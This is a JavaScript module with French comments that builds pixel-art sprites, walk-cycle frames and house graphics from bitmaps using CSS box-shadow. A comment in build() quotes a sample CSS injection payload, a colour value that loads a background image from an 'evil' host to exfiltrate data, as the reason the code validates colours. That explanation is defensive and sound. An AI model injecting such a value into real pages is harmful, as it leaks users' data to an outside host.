/* ============================================================
   ORCHESTRATOR — Générateur de sprites pixel-art (CSS box-shadow)
   Un même bitmap humanoïde 12×16, colorisé par département.
   ============================================================ */
window.SPRITE = (function () {

  // '.' transparent · o outline · k cheveux(foncé) · h cheveux · s peau
  // e yeux(glow) · b corps · g bande accent
  const BITMAP = [
    "....oooo....",
    "...okkkko...",
    "..okhhhhko..",
    "..ohssssho..",
    "..oseesseo..",
    "..ohssssho..",
    "...osssso...",
    "....oooo....",
    "...obbbbo...",
    "..obbggbbo..",
    ".obbbggbbbo.",
    ".obbbggbbbo.",
    ".obbbggbbbo.",
    ".oobbbbbboo.",
    "..ob.oo.bo..",
    "..oo.oo.oo..",
  ];

  const SKIN = "#e6c9a6", OUT = "#0b0c11", STRIPE = "#c8f04a";

  // ── frames de MARCHE (12×16) pour le village canvas ──
  // Les rangs 0-13 (tête + corps) sont communs ; seules les 2 dernières lignes
  // (jambes) changent. Cycle : 0 repos → 1 pied gauche → 2 contact → 3 pied
  // droit. La frame 0 sert aussi de pose immobile.
  const _TORSE = [
    "....oooo....", "...ohhhho...", "..ohhhhhho..", "..ohssssho..",
    "..oseesseo..", "..ohssssho..", "...osssso...", "....oooo....",
    "...obbbbo...", "..obbggbbo..", ".obbbggbbbo.", ".obbbggbbbo.",
    ".obbbggbbbo.", ".oobbbbbboo.",
  ];
  const _JAMBES = [
    ["...ob..bo...", "...oo..oo..."],   // 0 repos
    ["...oo..bo...", ".......oo..."],   // 1 pied gauche levé
    ["...ob..bo...", "...oo..oo..."],   // 2 contact (= repos)
    ["...ob..oo...", "...oo......."],   // 3 pied droit levé
  ];
  const WALK = _JAMBES.map((legs) => _TORSE.concat(legs));

  // un villageois DÉCORATIF (vie ambiante) : même base, sans la bande d'accent
  const _NPC_TORSE = _TORSE.map((r) => r.replace(/g/g, "b"));
  const NPC = [_JAMBES[0], _JAMBES[1]].map((legs) => _NPC_TORSE.concat(legs));

  // maison de département (16×16), toit colorable via la clé `r`
  const HOUSE = [
    ".......rr.......", "......rrrr......", ".....rrrrrr.....",
    "....rrrrrrrr....", "...rrrrrrrrrr...", "..rrrrrrrrrrrr..",
    ".rrrrrrrrrrrrrr.", ".owwwwwwwwwwwwo.", ".owggwwwwwwggwo.",
    ".owggwwwwwwggwo.", ".owwwwwwwwwwwwo.", ".owwwwddddwwwwo.",
    ".owwwwddddwwwwo.", ".owwwwddddwwwwo.", ".oooooooooooooo.",
    "................",
  ];

  // éclaircit/assombrit un hex
  function shade(hex, amt) {
    const n = parseInt(hex.slice(1), 16);
    let r = (n >> 16) + amt, g = ((n >> 8) & 255) + amt, b = (n & 255) + amt;
    const c = (x) => Math.max(0, Math.min(255, x)).toString(16).padStart(2, "0");
    return "#" + c(r) + c(g) + c(b);
  }

  function palette(hex) {
    return {
      o: OUT,
      s: SKIN,
      e: hex,                 // yeux = glow du département
      h: hex,
      k: shade(hex, -55),     // contour cheveux
      b: shade(hex, -30),     // corps
      g: STRIPE,              // bande accent (marque)
    };
  }

  // palette d'un BÂTIMENT : toit colorisé au département, mur sombre, vitre
  // lumineuse — cohérent avec le thème néon (pas de médiéval clair)
  function housePalette(hex) {
    return {
      o: OUT,                 // contour
      r: hex,                 // TOIT = couleur du département
      w: "#1b1d25",           // mur
      g: shade(hex, 40),      // vitre = éclat du département
      d: "#23262f",           // porte
    };
  }

  // renvoie le sprite colorisé, en fragment html`` (donc insérable tel quel)
  //
  // `hex` vient de /api/config, donc du backend, donc de données — et il
  // atterrit dans un `box-shadow`. Un attribut style n'est pas du texte :
  // `red;background-image:url(https://evil/?c=…)` n'a pas un caractère à
  // échapper et exfiltrerait depuis un localhost. On VALIDE (H.color), on
  // n'échappe pas.
  function build(rawHex, px) {
    px = px || 4;
    const hex = H.color(rawHex);
    const pal = palette(hex);
    const shadows = [];
    for (let y = 0; y < BITMAP.length; y++) {
      const row = BITMAP[y];
      for (let x = 0; x < row.length; x++) {
        const ch = row[x];
        if (ch === ".") continue;
        const col = pal[ch];
        if (!col) continue;
        shadows.push(`${x * px}px ${y * px}px 0 0 ${col}`);
      }
    }
    const w = 12 * px, h = 16 * px;
    // chaque "pixel" fait px×px : le carré de base est placé en haut-gauche
    // et box-shadow le recopie sur toute la grille sans laisser de trous.
    return H.html`<span class="sprite" style="width:${w}px;height:${h}px"
      ><span class="px" style="width:${px}px;height:${px}px;box-shadow:${shadows.join(",")}"></span></span>`;
  }

  // le village (canvas) consomme les DONNÉES pixel-art et les palettes ; il
  // fait le bake offscreen lui-même. build() reste pour le Bureau (views.js).
  return { build, WALK, NPC, HOUSE, BITMAP, palette, housePalette, shade };
})();
